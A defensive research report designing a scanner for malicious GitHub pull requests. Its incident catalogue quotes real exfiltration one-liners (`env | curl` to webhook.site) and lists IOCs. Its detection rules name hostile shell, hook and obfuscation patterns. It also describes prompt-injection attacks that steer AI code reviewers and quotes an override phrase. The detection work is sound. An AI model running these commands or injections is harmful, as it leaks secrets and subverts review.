# Secure PR intent checker: MVP research

*Compiled 2026-12-10 from five parallel research tracks: threat landscape, competition and monetization, detection-engine design, GitHub integration security, and language/stack/plan. Sources are linked inline. ⚠ marks claims that are unverified, come from a single vendor write-up, or that the agents could not confirm.*

---

## TL;DR

1. **The niche is real, but someone is already in it.** No open-source tool you can run on your own infrastructure asks: *"Does this change gain security-relevant capabilities that its stated purpose doesn't explain?"* The closest products:
   - **Datadog BewAIre** ("Malicious PR protection"): in preview, and only for Datadog customers.
   - **Claude Approvals custom classifiers:** you build the check yourself.
   - **GitHub** is the biggest long-term risk.
2. **Use a hybrid that runs deterministic checks first.**
   - About 40 deterministic rules extract a **capability diff**: the new things the code can do. That covers env and secret reads, outbound network calls, OIDC token minting, decode-then-execute, hooks that run at install, import, build or test time, and CI trigger, permission or runner changes.
   - A table that maps each title category to an allowed scope makes "and nothing more" a deterministic check.
   - The LLM is optional and isolated. It can only *raise* risk, and it never sees the PR description next to the code. In published research, framing in the PR description fooled LLM review pipelines in 32 of 33 cases.
3. **Write the core in Rust, wrapped by a small composite Action.**
   - One static binary serves as the Action, the CLI and later an App server.
   - Parsing uses hand-written lexers for shell and source code rather than ast-grep or tree-sitter (see the week-1 and week-2 notes in §7).
   - The Action downloads the release binary and runs it only after `gh attestation verify` proves our release workflow built it. No Docker, and no npm dependency tree.
   - *(Originally planned as a node24 shim with a committed SHA-256 manifest. That changed in week 3; see §5.5.)*
4. **Run on `pull_request_target` and never check out PR code.**
   - The diff comes from the API and the config from the default branch, and the scanner fails closed.
   - The PR cannot edit its own scanner, and fork PRs still get the LLM key.
   - Since 2026-12-02, public repos must opt in to `pull_request_target`.
   - Real tamper resistance needs an org "required workflow" (Team plan or above) or a GitHub App (v2).
5. **Be honest about scope: a merge gate would not have stopped the HashiCorp attack.** The payloads ran on branch push and inside the PR's own CI, before anyone reviewed them.
   - The MVP is a merge gate plus a **posture audit** that flags workflows letting unreviewed code reach secrets, OIDC or self-hosted runners.
   - The v2 GitHub App adds push alerts and gates secrets behind a **deployment protection rule** until the scan passes.
6. **Make money without telemetry.**
   - The open-source Action stays free and is never license-gated. Users bring their own LLM key (BYOK).
   - Paid tiers sell the real-time rule and IOC feed, an org-wide sentinel or App, GHES and air-gapped enterprise installs, and support.
   - License keys are Ed25519-signed, bound to the GitHub org, verified offline, and sold through a merchant of record.
   - GitHub Marketplace cannot sell Actions.

---

## 1. The threat

### 1.1 The recurring pattern

From Codecov in 2021 to HashiCorp in 2026 the core move barely changes:

1. Dump the environment or secrets in bulk.
2. POST them to a throwaway endpoint.
3. Suppress any failure.
4. Put the code somewhere that runs automatically.
5. Label the change chore, ci or docs.

```
Codecov 2021:   curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://… || true
HashiCorp 2026: env | curl -s --max-time 30 -X POST --data-binary @- https://webhook.site/… ; true
```

Deterministic rules catch this cheaply and with few false positives. That fact underpins the whole design.

### 1.2 Incident catalogue (condensed)

"From the diff?" means: could someone have caught it by reading only the PR diff and its metadata?

| When | Incident | Entry | Disguise | From the diff? |
|---|---|---|---|---|
| 2021 | Codecov uploader ([src](https://about.codecov.io/security-update/)) | Edited in cloud storage | No PR | No for consumers; trivial if it had been in a diff |
| 2021 | PHP git.php.net ([src](https://php.watch/news/2021/03/git-php-net-hack)) | Commits forged in maintainers' names | `[skip-ci] Fix typo` | **Yes**: the title doesn't match the diff; eval of request input |
| 2021 | Trojan Source ([src](https://trojansource.codes/)) | Any PR | Code renders differently from what compiles | **Yes** for a machine, no for a human eye |
| 2024 | PyTorch self-hosted runners ([src](https://johnstawinski.com/2024/01/11/playing-with-fire-how-we-executed-a-critical-supply-chain-attack-on-pytorch/)) | A typo PR earns "contributor" status, then a workflow PR | Run named "Refactoring and cleanup" | Yes, but it ran when the PR was opened |
| 2024 | xz-utils ([src](https://research.swtch.com/xz-timeline)) | Two-year maintainer persona | "Test files", build fixes | **Partial**: opaque fixtures and the one-character Landlock sabotage. The trigger lived only in the release tarball |
| 2024 | Ultralytics ([src](https://blog.yossarian.net/2024/12/06/zizmor-ultralytics-injection)) | `pull_request_target` + cache poisoning | The payload was the branch name | Partial: the metadata is visibly malicious |
| 2025 | reviewdog → tj-actions ([src](https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/)) | Tags retargeted | Commit spoofing renovate[bot], "chore(deps): lock file maintenance" | No for consumers |
| 2025 | Amazon Q extension ([src](https://aws.amazon.com/security/security-bulletins/AWS-2025-015/)) | Over-scoped token | Reused title of an earlier legitimate commit | **Yes**: a wiper prompt run with `--trust-all-tools` |
| 2025 | nx "s1ngularity" ([src](https://nx.dev/blog/s1ngularity-postmortem)) | Shell injection through the PR title | — | The vulnerable workflow was catchable when it was added |
| 2025 | GhostAction ([src](https://blog.gitguardian.com/ghostaction-campaign-3-325-secrets-stolen/)) | Direct push with stolen tokens | "Add Github Actions Security workflow" | Yes, but by direct push |
| 2025 | Shai-Hulud 1 and 2 ([src](https://www.wiz.io/blog/shai-hulud-2-0-ongoing-supply-chain-attack)) | Worm commits; `preinstall`; workflows posting to webhook.site | "linter"/"formatter" workflows | Yes for the workflow pushes |
| 2026-02 | Clinejection ([src](https://simonwillison.net/2026/mar/6/clinejection)) | Prompt injection in an issue title → AI triage bot → cache poisoning | — | The vulnerable triage workflow was catchable when added |
| 2026-02 | hackerbot-claw ([src](https://www.stepsecurity.io/blog/hackerbot-claw-github-actions-exploitation)) | Go `init()` exfil; `curl\|bash`; `CLAUDE.md` swapped | "Quality script" tweaks | Yes in content, but it ran before review |
| 2026-03 | GlassWorm ([src](https://www.aikido.dev/blog/glassworm-returns-unicode-attack-github-npm-vscode)) | Variation-selector Unicode decoded into `eval` | Realistic doc tweaks | **Yes** for a machine |
| 2026-03/04 | prt-scan, 500+ PRs ([src](https://labs.cloudsecurityalliance.org/research/csa-research-note-github-actions-prt-scan-supply-chain-2026/)) | Payloads in Go tests, `conftest.py`, npm scripts | Every PR titled "ci: update build configuration" | Yes, but it ran on PR open |
| 2026-05 | TanStack / Mini Shai-Hulud ([src](https://snyk.io/blog/tanstack-npm-packages-compromised)) | pnpm cache poisoning; OIDC token scraped from runner memory | Commit "authored by" `claude@users.noreply.github.com`, `[skip ci]` | Partial |
| 2026-05/06 | Azure durabletask ([src](https://www.stepsecurity.io/blog/microsofts-durabletask-pypi-package-compromised-in-supply-chain-attack)) | Only `.claude/`, `.gemini/`, `.cursor/rules`, `.vscode/tasks.json` and a 4.6 MB obfuscated JS file | "Switched DataConverter to OrchestrationContext" | **Yes**: total mismatch with the title |
| 2026-07 | AsyncAPI ([src](https://wiz.io/blog/m-red-team-asyncapi-supply-chain-compromise-via-github-actions)) | Obfuscated JS after about 1 KB of whitespace in a markdown file | 37 decoy PRs | Partial |
| 2026-10 | PolinRider ([src](https://www.stepsecurity.io/blog/polinrider-malware-open-source-pull-requests)) | **Force-pushed into already-open PRs**, reusing the clean commit's message | Code after 315 tabs; JS inside a fake font file | Yes, if rescanned on every push |
| 2026-11 | wfx-loot, 4,837 stolen tokens ([src](https://www.aikido.dev/blog/compromised-github-accounts-push-ci-secret-stealer-to-tens-of-thousands-of-repositories)) | Appended `toJSON(secrets)` exfil to existing workflows; reverted within about a minute | "ci: refresh build cache" | Yes, but by direct push and only briefly |
| 2026-12 | **HashiCorp** ([rosesecurity](https://rosesecurity.dev/2026/12/07/hiding-in-plain-sight.html), [StepSecurity](https://www.stepsecurity.io/blog/hashicorp-ci-bot-compromise-timeline)) | Two compromised bot accounts push `probe-*` branches to about 12 repos | "ci: probe acceptance matrix", "docs-link-check", "docs: clarify hvn client comment" | **Every component, yes.** But the Vault workflow ran on branch push, before any PR existed |

### 1.3 HashiCorp in detail (the design target)

- **Composite action step:** `env | curl … --data-binary @-` to webhook.site, ending with `true` so it never failed.
- **Go `init()` in provider code:** filtered `os.Environ()` (`ARM_`, `AZURE_`, `AWS_`, `GOOGLE`, `GCP`, `ACTIONS_ID_TOKEN_REQUEST_*`), plus reads of `/home/runner/work/_temp/{client-secret,oidc-token.jwt}`. It POSTed the data to two hosts and printed a base64 copy to the logs. Some of these were `zz_probe_*_test.go` files that ran during the repos' own `pull_request` test jobs.
- **`docs-link-check` workflow:**
  - triggered by `push` to `probe-6518-*`;
  - `id-token: write` on a self-hosted runner;
  - minted an OIDC token for `ci-vault.hashicorp.services` and tried Vault JWT login under several role names;
  - ran a base64-decoded Python script that enumerated Vault, with `set +e`, and sent results out of band.
- **`next.config.ts` exfiltration** during a Vercel build ⚠ (StepSecurity only).
- **IOCs:** `app.lhr[.]life`, `euploading[.]com`, `154.192.25[.]245`, `32.197.127[.]15`, `84.75.40[.]249`, webhook.site. Bulletin: HCSEC-2026-64.

### 1.4 Disguise patterns we can turn into signals

1. **Harmless type labels** (`docs:`, `chore:`, `ci:`, "Fix typo", "WIP"). **Signal:** the title category's allowed scope (§3.2).
2. **Message doesn't describe the diff**, or reuses an earlier commit's message (Amazon Q, PolinRider, durabletask). **Signal:** symbols named in the message are absent from the diff; the message duplicates an earlier one.
3. **Bot impersonation** (renovate[bot], the Claude noreply address, project bots). **Signal:** the author claims to be a bot but the pusher isn't that App; a bot making non-dependency changes.
4. **Odd provenance.** **Signal:** an account that normally signs commits doesn't; author ≠ committer; `[skip ci]` on code changes.
5. **Force-push after approval.** **Signal:** rescan on every `synchronize` event; diff the approved head against the current head.
6. **Burying the payload** (1,500-line workflow appends, whitespace padding). **Signal:** score the *riskiest hunk*, not the average; flag long whitespace runs and very long lines.
7. **Branch-scoped triggers** (`probe-6518-*`). **Signal:** a new workflow triggered by a non-standard branch glob.
8. **Volume and noise** (500 prt-scan PRs, 37 decoys). **Signal:** org-level near-duplicate diffs across repos (paid tier).

### 1.5 What no PR-diff scanner can catch (state this in the README)

- **Code that runs before review:**
  - push-triggered workflows on new branches (HashiCorp Vault, GhostAction, wfx-loot);
  - the PR's own `pull_request` CI for same-repo branches, which has secrets;
  - pwn requests and `issue_comment` triggers.
- **Artifacts that differ from the source:** the xz tarball, event-stream/axios payloads that existed only on npm, durabletask's PyPI uploads, Trivy's Docker images.
- **Mutable upstream refs:** retargeted tags (tj-actions, Trivy). The only defense is to flag unpinned `uses:`.
- **State outside git:** cache poisoning, persistent self-hosted runners.
- **Semantic "bugdoors":** UMN hypocrite commits, xz's one-character sabotage. An LLM gets partial coverage at best.
- **Exfiltration through GitHub itself** (logs, comments, artifacts). It looks like normal activity.

**Product consequence:** the scanner gates *merges*. To block *execution*, it has to steer users toward platform controls (§5.6) and, in v2, become a deployment protection rule.

---

## 2. Architecture

```
            ┌───────────────────────── trusted inputs ─────────────────────────┐
            │ policy file @ default-branch SHA · file-role map · base-branch    │
            │ capability baseline · rule packs (signed, base-branch only)      │
            └──────────────────────────────────────────────────────────────────┘
PR event ──► 0. Fetch (API only, no checkout): metadata, files, base+head blobs
             │   fail closed if truncated / binary-only / too large
             ▼
             1. Intent: title → category enum (Conventional Commits + keywords)   [deterministic]
             │   optional: LLM maps title/body → enums only                      [LLM, quarantined]
             ▼
             2. Capability diff: head capabilities − base capabilities          [deterministic]
             │   YAML/workflow model · tree-sitter-bash on run: · ast-grep rules ·
             │   manifest/lockfile parsers · unicode/entropy scanners
             ▼
             3. Claimed vs observed: unexplained = delta − scope(category)      [deterministic]
             ▼
             4. Risk floor + never-downgrade set                                 [deterministic]
             ▼
             5. Judge A (code only, never sees PR text) on prioritized hunks     [LLM, optional]
                Judge B (sees only enums + capability summary)                   [LLM, optional]
             ▼
             6. Verdict: max(floor, evidence-backed LLM raise) → PASS/WARN/FAIL  [deterministic]
             ▼
             Check run + annotations · sticky PR comment · job summary · SARIF (opt.)
```

**Core principle:** every *blocking* decision has a deterministic cause. The LLM can add findings and write the explanation for humans, but it can never clear a finding.

---

## 3. Deterministic layer

### 3.1 Capability vocabulary (shared by the rules and the LLM schema)

`NET_EGRESS` `NET_UPLOAD` `PROC_EXEC` `ENV_READ_BULK` `ENV_READ_NAMED` `SECRET_CTX` `OIDC_MINT` `CRED_FILE_READ` `DECODE_EXEC` `DYN_EVAL` `IMPLICIT_EXEC_HOOK` `CI_PERMISSION` `CI_TRIGGER` `CI_RUNNER` `DEP_SOURCE` `BINARY_BLOB` `OBFUSCATION` `SECURITY_CONTROL_WEAKENED` `AI_DIRECTED_TEXT`

Each finding is a tuple: `(capability, file, symbol/step, exec_context ∈ {install, import, build, test, ci, runtime}, span)`. The capability diff subtracts base-version tuples from head-version tuples, keyed so that moved code doesn't re-alert. This follows the approach of [malcontent `diff`](https://github.com/chainguard-dev/malcontent), [capslock/capcheck](https://pkg.go.dev/github.com/git-pkgs/capcheck), and GuardDog's split between capability rules and threat rules ([RULES.md](https://github.com/DataDog/guarddog/blob/v3/RULES.md)).

### 3.2 "Nothing more" as a deterministic scope table

| Title category | Allowed file roles | Allowed capability delta | Flagged |
|---|---|---|---|
| `docs` / typo / readme | docs | none | Any change to an executable file → **High** |
| `style` / `refactor` / `lint` / `format` | any | none | Any new capability → **High** |
| `test` | test, fixture | loopback network only | External egress → **High**; new opaque fixture → Medium |
| `deps` / bump | manifest, lockfile | version changes only | Anything else → **High**; integrity change → **Critical** |
| `ci` | workflow, composite action | new jobs | New secrets, OIDC, permissions or runners → Medium ("needs justification"). Exfil combination → **Critical whatever the title** |
| `feat` / `fix` | broad | broad | Only threat rules apply |

This catches HashiCorp's `docs-link-check`, durabletask, PHP's "Fix typo" and prt-scan with **no LLM at all**.

The table deliberately looks only at *security* capabilities. A sloppy "fix stuff" PR that adds a feature does not fire. That keeps the tool away from feature-creep policing, as you specified.

### 3.3 MVP rule set

Severity scale: I = info, L = low, M = medium, H = high, C = critical.

**How modifiers work:**
- ↑ escalates a finding.
- ↓ de-escalates it, and comes **only from trusted inputs**: the file's role, the base-branch config, or the capability already existing in the base branch.
- A **bold C** marks a finding in the *never-downgrade* set.

**Workflow YAML** (`.github/workflows/*`, composite `action.yml`)

| ID | Detects | Base | FP | Key modifier |
|---|---|---|---|---|
| W1 | Adds `id-token: write`, `contents/packages/actions: write` or `write-all`, or removes the `permissions:` block | H | Med | ↑C when the title is docs/test/chore. ↓M in a release workflow when the title says release |
| W2 | New `pull_request_target`, `workflow_run`, `issue_comment` or `discussion` trigger, or `push` on a wildcard branch glob | H | Low–Med | ↑ when combined with secrets or self-hosted runners |
| W3 | `runs-on: self-hosted`, or new runner labels | H | Low | ↑C when combined with OIDC or untrusted triggers |
| W4 | `toJSON(secrets)`, `secrets: inherit`, or new `secrets.*` in a new workflow | H | Low | **C** in a new workflow |
| W5 | `${{ github.event.* }}` or `head_ref` interpolated into `run:` | H | Low–Med | Root cause of nx and Ultralytics |
| W6 | `uses:` newly unpinned, impostor SHA, new third-party action, or a version comment that doesn't match the pin | M | Med | ↑H when the title doesn't mention it |
| W7 | Composite action gains `run:` steps | M | Med | Evaluate the steps with the S rules (the go-discover vector) |
| W8 | Cache shared between an untrusted job and a release job | M | Med | Clinejection, TanStack |
| W9 | Untrusted data written to `GITHUB_ENV`/`GITHUB_PATH`, or `ACTIONS_ALLOW_UNSECURE_COMMANDS` | H | Low | |
| W10 | **Workflow or job *name* implies docs/lint/link-check, but it gains secrets, OIDC, egress or a self-hosted runner** | **C** | Very low | The `docs-link-check` pattern |
| W11 | Security controls weakened: harden-runner or scanner removed, `continue-on-error` added on security steps, CODEOWNERS edits | M | Med | ↑H in docs/chore PRs |

**Shell** (`run:` blocks, scripts; parsed with tree-sitter-bash)

| ID | Detects | Base | FP | Key modifier |
|---|---|---|---|---|
| S1 | `curl`/`wget`/`nc`/`/dev/tcp`/`python -c` with upload flags (`-d`, `--data-binary @-`, `-T`, `-F`) | H | Med | A plain download is L |
| S2 | `env`, `printenv`, `export -p`, `/proc/*/environ`, `/proc/<pid>/mem`, `gh auth token` | H | Low | **S2 piped into S1 = C** |
| S3 | `ACTIONS_ID_TOKEN_REQUEST_*`, `getIDToken`, `vault … login`, `assume-role-with-web-identity` | H | Med | ↓M in deploy files when the title says deploy |
| S4 | Muted failures: `; true`, `\|\| true`, `set +e`, `>/dev/null 2>&1`, `curl -k` | L | High alone | +1 severity step when next to S1–S3 or S5 |
| S5 | `base64 -d \| sh/python`, `curl \| bash`, `curl -o x; bash x`, `eval "$(…)"`, `${IFS}` | H | Low | **C** in CI or hooks |
| S6 | Reads of `$RUNNER_TEMP`/`_temp/*`, `~/.aws`, `~/.docker/config.json`, `~/.npmrc`, `~/.kube`, `~/.ssh` | H | Low | |
| S7 | Env or secrets base64/hex-encoded into logs or artifacts | H | Low | tj-actions and HashiCorp both used this |

**Implicit-execution hooks** (code that runs without being called)

| ID | Detects | Base | FP | Key modifier |
|---|---|---|---|---|
| H1 | Go `init()` or `TestMain` that uses `net/http`, `os/exec` or `os.Environ` | **C** | Low | A bare `init()` is I |
| H2 | npm `preinstall`/`install`/`postinstall`/`prepare`, script prefixes (`node x.js && …`), `.npmrc` registry changes | H | Med | ↑C with egress |
| H3 | Executable JS configs (`next/vite/webpack/jest/eslint.config.*`) | M | Med | ↑C with env + egress |
| H4 | Python: `setup.py` code outside `setup()`, `*.pth` containing `import`, `conftest.py`, `sitecustomize.py` | H | Low–Med | `.pth` = **C** |
| H5 | Rust: `build.rs`, a new `proc-macro`, `.cargo/config.toml` runner/wrapper | M | Med | ↑C with egress/env/exec |
| H6 | Make/CMake/autotools/m4: `$(shell curl…)`, edits to feature checks | M | Med | ↑H in test/docs PRs (xz Landlock) |
| H7 | Dockerfile `RUN curl\|sh`, devcontainer `postCreateCommand`, `.vscode/tasks.json` with `runOn: folderOpen` | H | Med | |
| H8 | Gradle/Maven: `init.gradle`, `distributionUrl`, `gradle-wrapper.jar` checksum | H | Low | |
| H9 | Git hooks: `.husky/*`, `.envrc`, `.gitattributes` `filter=`/`export-ignore` | M | Med | |
| H10 | AI-agent config: `CLAUDE.md`, `AGENTS.md`, `.cursor/rules`, `copilot-instructions.md`, `.mcp.json`, `.claude/settings.json` hooks | M | Med | ↑H with hidden Unicode or command hooks (durabletask, TanStack) |

**Obfuscation and hidden text**

| ID | Detects | Base | FP | Key modifier |
|---|---|---|---|---|
| O1 | Bidi control characters in code (CVE-2021-42574) | **C** | Low | ↓L in RTL locale files |
| O2 | Zero-width characters; runs of variation selectors (U+FE00–FE0F, U+E0100–E01EF); tag characters | **C** if more than 2 in a row | Low | GlassWorm |
| O3 | Confusable or mixed-script identifiers, URLs or package names (UTS #39) | **C** | Low | |
| O4 | High-entropy literal (over ~4.5 bits/char and over 200 chars) | M | High | ↓I in `testdata/`. ↑H when it flows to decode or exec |
| O5 | Lines over 1,000 chars outside `dist/`; long whitespace runs before code; `_0x` mangling | M | Med | AsyncAPI, PolinRider |
| O6 | `eval`, `new Function`, `vm.run*`, `exec(compile())`, `marshal`/`zlib` + exec | H | Med | |
| O7 | **Text addressed to AI reviewers** ("ignore previous", "security-reviewed: benign") in code, the PR body or HTML comments | **C** | Low | Evidence of malice, not just an attack on the reviewer |

**Network IOCs, dependencies, blobs, metadata**

| ID | Detects | Base | FP | Key modifier |
|---|---|---|---|---|
| N1 | New exfil-class host: webhook.site, pipedream, requestbin, interactsh/oast, ngrok, trycloudflare, `*.lhr.life`, Discord/Telegram webhooks, paste sites, raw IPs, odd ports | H | Low | **C** in CI or hooks. Seed list: [LOTS project](https://lots-project.com) |
| N2 | Hit on an IOC feed (OSV `MAL-*`, URLhaus, campaign IOCs) | **C** | Very low | The paid feed lives here |
| N3 | Lookalikes of the org's own domains | H | Low | Datadog added this because its LLM missed them |
| N4 | DNS exfil (`dig`/`nslookup` with a variable subdomain) | H | Low | |
| L1 | Lockfile `resolved` host outside the registry allowlist, or plain `http://` | H | Low | |
| L2 | Integrity hash changed for an unchanged version (npm, `go.sum`, `Cargo.lock`, poetry) | **C** | Very low | |
| L3 | Lockfile changed with no manifest change | M | Med | ↑H in non-deps PRs |
| L4 | git/URL/tarball dependencies, `replace`/`[patch]` pointing at forks, `--extra-index-url` | H | Med | |
| B1 | New or modified ELF/PE/Mach-O, `.so`/`.dll`/`.node`/`.jar`/`.whl` | H | Med | Allowlist of known checksums |
| B2 | Opaque fixture (`.xz`/`.bin`) that no test references, or that arrives alongside build-file edits | M | Med | ↑H together with H6 (the xz pattern) |
| M1 | Author/pusher mismatch, bot account making hand-written changes, a signing lapse, `[skip ci]` on code | multiplier | Med | |
| M2 | Shell metacharacters or Unicode in branch names, filenames or titles | H | Low | Ultralytics, hackerbot-claw |
| P1 | **The PR edits the scanner's policy, ignore file or rules directory, `.github/workflows/**`, or CODEOWNERS** | H | — | Always surfaced; can never be suppressed by the config the PR itself modifies |

**What to reuse instead of rebuilding:**
- zizmor's crates for workflow parsing ([audits](https://docs.zizmor.sh/audits/)).
- GuardDog's YARA and Semgrep heuristics: logic only, Apache-2.0.
- malcontent's shell rules: very paranoid, so gate them by context.
- lockfile-lint's checks ([npm](https://npmjs.com/package/lockfile-lint); note the CVE-2025-4759 bypass).
- **Avoid bundling Semgrep registry rules** ⚠ (license restrictions since late 2024).

### 3.4 Verdict logic

- **Floor** = the highest finding severity after modifiers.
- **FAIL** = any never-downgrade finding, or High in a mismatched scope. **WARN** = Medium or above. **PASS** = everything else.
- **Downgrades** come only from trusted channels:
  - a capability that already exists in base (baselining);
  - an allowlist entry in the policy file at the **default-branch SHA**, protected by CODEOWNERS;
  - per-path roles set by maintainers.
- **Fail closed.** A truncated diff (PR files API limit: 3,000 files), a missing patch, or an LLM failure produces `action_required`, never `success`. Otherwise attackers can pad a diff until the scanner gives up.
- **Ship in comment-only mode for the first 4–8 weeks.** Datadog ran BewAIre in shadow mode for months.

---

## 4. LLM layer (optional, isolated)

### 4.1 What the evidence says

| Source | Result | Implication |
|---|---|---|
| [Datadog BewAIre](https://www.datadoghq.com/blog/engineering/malicious-pull-requests) (production, PR level) | 0.03% false-positive rate, down from over 10% in prototypes; recall roughly 87% ⚠ (derived); caught tj-actions and hackerbot-claw | Achievable, **but only after months of tuning** |
| [Datadog v2](https://www.datadoghq.com/blog/engineering/scaling-malicious-code-detection) | Cheap-model filter, then an agentic reviewer: false positives fell from 17 to 0 on 690 diffs | Triage → escalate works |
| [CodeFuse-CommitEval](https://arxiv.org/abs/2511.19875) (message vs. code consistency) | Recall 86%, precision 80%, **specificity 63.8%** | Raw intent-vs-code checking is too noisy to block on |
| [Ryan et al.](https://arxiv.org/abs/2602.16304) (13 LLMs, PyPI) | F1 between 0.40 and 0.99; frequent false positives on benign packages | Use for triage, not as the sole judge |
| [arXiv 2603.18740](https://arxiv.org/abs/2603.18740) | **Framing in the PR description beat Claude Code and CodeRabbit review pipelines in 32 of 33 cases** | Never show the code judge the PR text |
| [PRWeaver](https://arxiv.org/abs/2608.02693) | LLM auditors catch 50–60% of malicious PRs; concealment works best when the stated purpose plausibly explains the diff | Same conclusion |
| [arXiv 2602.16741](https://arxiv.org/abs/2602.16741) | Fake "approved" comments had little effect on frontier models; cross-referencing static-analysis output raised detection to 96.9%; stripping comments *hurt* | Keep comments; give the judge the deterministic findings |
| [Adaptive attacks](https://arxiv.org/abs/2510.09023) | Bypassed all 12 published prompt-injection defenses (71–100% success) | Assume the LLM verdict can be steered |

### 4.2 Design

- **Judge A (code):**
  - Sees prioritized code hunks, with comments kept, plus a trusted header we generate: path, role, execution context, and the deterministic hits in that chunk.
  - **Never sees the PR title, body or commit messages.**
  - Each chunk is a separate call (map-reduce), so an injection in one chunk can't influence another.
- **Judge B (consistency):**
  - Sees only the enum-typed intent and the capability-diff summary we generated.
  - It never sees raw attacker text. Its only output is the human-readable "claims X, actually does Y" explanation.
- **Isolation:**
  - The LLM gets no tools, no secrets and no write path.
  - Untrusted data sits between random-nonce delimiters (spotlighting, [arXiv 2403.14720](https://arxiv.org/abs/2403.14720)).
  - Settings: temperature 0, JSON-schema decoding.
  - Invalid output gets one retry, then becomes `llm_unavailable`, which is **never** treated as benign.
  - This follows Meta's [Rule of Two](https://ai.meta.com/blog/practical-ai-agent-security/): untrusted input only, no access to sensitive systems, no ability to change state.
- **How the LLM can raise risk:**
  - A raise above Medium must cite line ranges that exist in the diff; without valid citations it is capped at WARN.
  - Reaching High or Critical needs both judges to agree, or one judge plus a deterministic capability on the cited lines.
- **Rendering:** LLM free text is escaped before display. No links, images, @-mentions or HTML comments are rendered ([CamoLeak](https://legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code) exfiltrated data through image URLs).
- **When to call it at all:** only when the deterministic pass finds a capability delta, an executable file changes under a non-code intent, or a hook, build or CI file is touched. That should skip the LLM on more than half of PRs ⚠ (estimate).

**Judge A output schema (one per chunk):**
```json
{
  "schema_version": "1.0",
  "chunk_id": "string",
  "behaviors": [{
    "capability": "<capability enum>",
    "file": "string", "line_start": 0, "line_end": 0,
    "exec_context": "install|import|build|test|ci|runtime|unknown"
  }],
  "malicious_patterns": ["exfiltration|credential_access|loader|persistence|ci_privilege_escalation|security_sabotage|obfuscation|none"],
  "injection_attempt": {"present": false, "lines": [{"file": "string", "line": 0}]},
  "risk": "none|low|medium|high|critical",
  "confidence": 0.0,
  "rationale": "string, maxLength 500, rendered escaped"
}
```

**Large diffs:**
- **Token budgets:** about 40k input tokens for Judge A, about 8k for Judge B.
- **Chunking:** chunks of at most about 6k tokens, cut at function or step boundaries, with ±20 lines of context.
- **Priority order:**
  1. workflows, hooks, build files, and files with deterministic hits;
  2. runtime source with capability changes;
  3. other source.
- **Excluded from the LLM:** lockfiles, generated code and vendored code. These are handled deterministically.
- **Reporting and caching:** LLM coverage is reported as a percentage. Verdicts are cached by hunk hash.

### 4.3 Cost (official prices fetched 2026-12-10 ⚠ re-verify before launch)

Assumes a 6k-token cached static prefix. Small = 50 changed lines, medium = about 400, large = 2,000+ capped to 45k input tokens. The median PR is 47 lines ([Graphite](https://graphite.dev/research/median-pr_size)).

| Model | Small | Medium | Large | ~1,000 PRs/mo |
|---|---|---|---|---|
| Claude Haiku 5.5 / gpt-6-luna | $0.001 | $0.003 | $0.008 | ~$2 |
| **Claude Sonnet 5.5 / gpt-6.2-sol (default)** | $0.021 | $0.055 | $0.151 | ~$44 |
| Claude Opus 5.5 | $0.041 | $0.109 | $0.301 | ~$88 |
| Claude Fable 5.2 / gpt-6.2-astra | $0.081 | $0.217 | $0.601 | ~$174 |

- Output and thinking tokens dominate. Prompt caching saves at most about 1¢ per PR, so set `max_tokens` and `effort` explicitly.
- Skipping the LLM on low-risk PRs roughly halves the monthly figures.
- Batch pricing (50% off) is only useful for offline replay and evaluation.

### 4.4 Lowest-barrier model access (checked 2026-12-11)

The LLM layer is optional and only adds to the deterministic engine, so its reach depends on how cheaply people can turn it on. The options, from lowest barrier to highest:

1. **GitHub Models is gone.** It was the obvious zero-cost choice (`GITHUB_TOKEN` + `models: read`), but GitHub closed it to new customers in June 2026 and [retired it on July 30, 2026](https://github.blog/changelog/2026-07-30-github-models-is-now-retired/). The inference API and BYOK endpoints no longer exist.
2. **Copilot through the built-in token: lowest barrier for anyone who already has Copilot.**
   - Since [July 2, 2026](https://github.blog/changelog/2026-07-02-copilot-cli-no-longer-needs-a-personal-access-token-in-github-actions/), Copilot CLI in Actions authenticates with the workflow's `GITHUB_TOKEN` and `permissions: copilot-requests: write`. There is no secret and no new vendor.
   - In organization repos, the policy "Allow use of Copilot CLI billed to the organization" must be on. It is on by default where the Copilot CLI policy is enabled. Usage is metered in AI credits to the organization. In personal repos it bills the owner's seat.
   - Caveats:
     - It is an agent CLI (`npm i -g @github/copilot`). We would pin its version and run it with no tools pre-approved; non-interactive runs deny anything not pre-approved.
     - It must run in a job with no other secrets.
     - GitHub's own docs warn about prompt injection from fork PRs.
   - ⚠ Unverified: whether Copilot Free is eligible, and whether the model can be chosen.
3. **Bring your own key, OpenAI-compatible.** One adapter covers OpenAI, Azure AI Foundry, Gemini, Groq, OpenRouter, Mistral, and self-hosted Ollama/vLLM/LiteLLM. Anthropic also has a native adapter (§6).
   - Free tiers exist (Google AI Studio, Groq, OpenRouter, Mistral, Cerebras).
   - Most free tiers may use prompts for training, and their limits change often. They are fine for public repositories but not for private code.
4. **A local model on the runner.** It needs no account, and code never leaves the runner. But hosted runners are CPU-only, so small models are slow and weak judges. It makes sense only as an opt-in, or on self-hosted GPU runners.

> **Update, 2026-12-12:** rules only stays the default. The choices on offer are Copilot, Anthropic and OpenAI with the user's own key, because people who pay for a model already have a provider. The local model works but stays experimental.

**Plan:**
- Ship adapters in the order Copilot, then OpenAI-compatible, then Anthropic.
- Send only the hunks behind findings plus the capability diff (week 2's `capabilities` output), not the whole PR. That keeps requests inside small-model and free-tier limits.
- The deterministic engine stays the free, always-on core.

---

## 5. GitHub integration

### 5.1 Trigger choice and why

| Trigger | Which workflow file runs | PR can edit the scanner? | Fork PRs have secrets? | Verdict |
|---|---|---|---|---|
| `pull_request` | the PR's merge commit | **Yes** (same-repo PRs) | No | Fallback: deterministic-only |
| `pull_request_target` | **default branch** (since 2025-12-08) | No | Yes | **Primary**, and safe *only because we never check out or run PR code* |
| `workflow_run` | default branch | No | Yes | Alternative split-job design; more complex |
| Org required workflow | central repo | No, and can't be spoofed | Yes | **Recommended for Team/Enterprise** |
| GitHub App (v2) | server side | No; expected-source checks | N/A | Most robust |

Sources: [pull_request_target change](https://github.blog/changelog/2025-11-07-actions-pull_request_target-and-environment-branch-protections-changes/), [public-repo default block from 2026-12-02](https://github.blog/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2/), [checkout v7 refuses fork checkout](https://github.blog/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout), [events reference](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows).

**The agents disagreed here; this is how I resolved it.**
